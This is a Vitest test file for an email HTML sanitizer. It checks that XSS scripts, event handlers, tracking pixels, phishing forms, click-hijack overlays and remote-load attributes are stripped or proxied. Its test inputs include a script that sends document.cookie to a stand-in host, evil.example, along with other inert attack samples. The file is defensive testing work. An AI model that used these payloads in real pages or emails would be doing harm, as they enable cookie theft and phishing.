import { describe, expect, it } from 'vitest';
import { sanitizeEmailHtml, unwrapClickTracker } from '../src/services/email/content-sanitizer.js';

const PROXY = 'http://localhost:3000';

describe('sanitizeEmailHtml', () => {
  it('renders XSS payloads inert (scripts and event handlers stripped)', () => {
    const { sanitizedHtml } = sanitizeEmailHtml(
      `<p>hi</p><script>document.location='https://evil.example/'+document.cookie</script>` +
        `<img src="https://cdn.example.com/x.png" onerror="alert(1)">` +
        `<a href="javascript:alert(1)">click</a>`,
      { proxyBase: PROXY },
    );
    expect(sanitizedHtml).not.toContain('<script');
    expect(sanitizedHtml).not.toContain('onerror');
    expect(sanitizedHtml).not.toContain('javascript:');
    expect(sanitizedHtml).toContain('<p>hi</p>');
  });

  it('removes 1x1 tracking pixels', () => {
    const { sanitizedHtml } = sanitizeEmailHtml(
      `<img src="https://tracker.example.com/open.gif" width="1" height="1">` +
        `<img src="https://cdn.example.com/hero.jpg" width="600" height="300">`,
      { proxyBase: PROXY },
    );
    expect(sanitizedHtml).not.toContain('open.gif');
    expect(sanitizedHtml).toContain('hero.jpg');
  });

  it('removes images served from known tracker hosts even when full-size', () => {
    const { sanitizedHtml } = sanitizeEmailHtml(
      `<img src="https://open.substack.com/track/open.gif?token=abc" width="600" height="300">`,
      { proxyBase: PROXY },
    );
    expect(sanitizedHtml).not.toContain('open.substack.com');
  });

  it('rewrites surviving images through the proxy', () => {
    const { sanitizedHtml } = sanitizeEmailHtml(
      `<img src="https://cdn.example.com/hero.jpg" width="600">`,
      { proxyBase: PROXY },
    );
    expect(sanitizedHtml).toContain(
      `${PROXY}/proxy/image?url=${encodeURIComponent('https://cdn.example.com/hero.jpg')}`,
    );
    expect(sanitizedHtml).not.toContain('src="https://cdn.example.com/hero.jpg"');
  });

  it('unwraps click trackers that embed the destination in a query param', () => {
    const wrapped = `https://click.mailchimp.com/track?u=abc&url=${encodeURIComponent(
      'https://morningbrew.com/daily',
    )}`;
    const { sanitizedHtml } = sanitizeEmailHtml(`<a href="${wrapped}">read</a>`, {
      proxyBase: PROXY,
    });
    expect(sanitizedHtml).toContain('href="https://morningbrew.com/daily"');
  });

  it('computes word count and read time at 240 wpm', () => {
    const words = Array.from({ length: 480 }, (_, i) => `word${i}`).join(' ');
    const result = sanitizeEmailHtml(`<p>${words}</p>`, { proxyBase: PROXY });
    expect(result.wordCount).toBe(480);
    expect(result.estimatedReadMinutes).toBe(2);
    expect(result.readTimeSeconds).toBe(120);
  });

  it('strips forms and inputs', () => {
    const { sanitizedHtml } = sanitizeEmailHtml(
      `<form action="https://phish.example.com"><input name="password"></form><p>body</p>`,
      { proxyBase: PROXY },
    );
    expect(sanitizedHtml).not.toContain('<form');
    expect(sanitizedHtml).not.toContain('<input');
    expect(sanitizedHtml).toContain('<p>body</p>');
  });
});

describe('unwrapClickTracker', () => {
  it('returns the embedded URL when present', () => {
    expect(unwrapClickTracker('https://t.example.com/r?u=https%3A%2F%2Freal.com%2Fpost')).toBe(
      'https://real.com/post',
    );
  });

  it('leaves URLs without embedded destinations alone', () => {
    expect(unwrapClickTracker('https://example.com/article?id=5')).toBe(
      'https://example.com/article?id=5',
    );
  });

  it('ignores non-http embedded values', () => {
    expect(unwrapClickTracker('https://t.example.com/r?url=ftp%3A%2F%2Fx')).toBe(
      'https://t.example.com/r?url=ftp%3A%2F%2Fx',
    );
  });
});

describe('style attribute', () => {
  it('drops a CSS background-image tracking beacon', () => {
    // Only `<img src>` is proxied, so a beacon on `style` bypassed the
    // tracker-host list and the 1x1 detector entirely.
    const { sanitizedHtml } = sanitizeEmailHtml(
      '<div style="background-image:url(https://tracker.example/open?u=123)">hi</div>',
    );
    expect(sanitizedHtml).not.toContain('tracker.example');
    expect(sanitizedHtml).not.toContain('style=');
    expect(sanitizedHtml).toContain('hi');
  });

  it('drops a full-viewport click-hijack overlay', () => {
    const { sanitizedHtml } = sanitizeEmailHtml(
      '<a href="https://evil.example" style="position:fixed;inset:0;z-index:99999;display:block">.</a>',
    );
    expect(sanitizedHtml).not.toContain('position:fixed');
    expect(sanitizedHtml).not.toContain('style=');
  });

  // F-10: every element or attribute that loads a remote URL without being an
  // <img src> walks past the proxy, the tracker-host list and the 1×1 detector.
  describe('remote-load vectors outside <img src> (F-10)', () => {
    it.each([
      [
        'table background',
        '<table background="https://tracker.example/a.gif"><tr><td>x</td></tr></table>',
      ],
      [
        'cell background',
        '<table><tr><td background="https://tracker.example/b.gif">x</td></tr></table>',
      ],
      ['background on a div', '<div background="https://tracker.example/d.gif">x</div>'],
      ['video poster', '<video poster="https://tracker.example/p.jpg"></video>'],
      ['video src', '<video src="https://tracker.example/v.mp4"></video>'],
      ['audio src', '<audio src="https://tracker.example/a.mp3"></audio>'],
      ['media source', '<video><source src="https://tracker.example/s.mp4"></video>'],
      ['caption track', '<video><track src="https://tracker.example/t.vtt"></video>'],
      ['picture source', '<picture><source srcset="https://tracker.example/s.png"></picture>'],
    ])('never stores %s', (_label, html) => {
      const { sanitizedHtml } = sanitizeEmailHtml(html, { proxyBase: PROXY });
      expect(sanitizedHtml).not.toContain('tracker.example');
    });

    it('keeps the text around a stripped background', () => {
      const { sanitizedHtml } = sanitizeEmailHtml(
        '<table><tr><td background="https://tracker.example/b.gif">Hello reader</td></tr></table>',
        { proxyBase: PROXY },
      );
      expect(sanitizedHtml).toContain('Hello reader');
    });

    it('keeps the <img> inside a <picture>, proxied', () => {
      const { sanitizedHtml } = sanitizeEmailHtml(
        '<picture><source srcset="https://tracker.example/s.png"><img src="https://cdn.example.com/a.png" width="600" height="300"></picture>',
        { proxyBase: PROXY },
      );
      expect(sanitizedHtml).toContain(`${PROXY}/proxy/image?url=`);
      expect(sanitizedHtml).not.toContain('tracker.example');
    });
  });
});
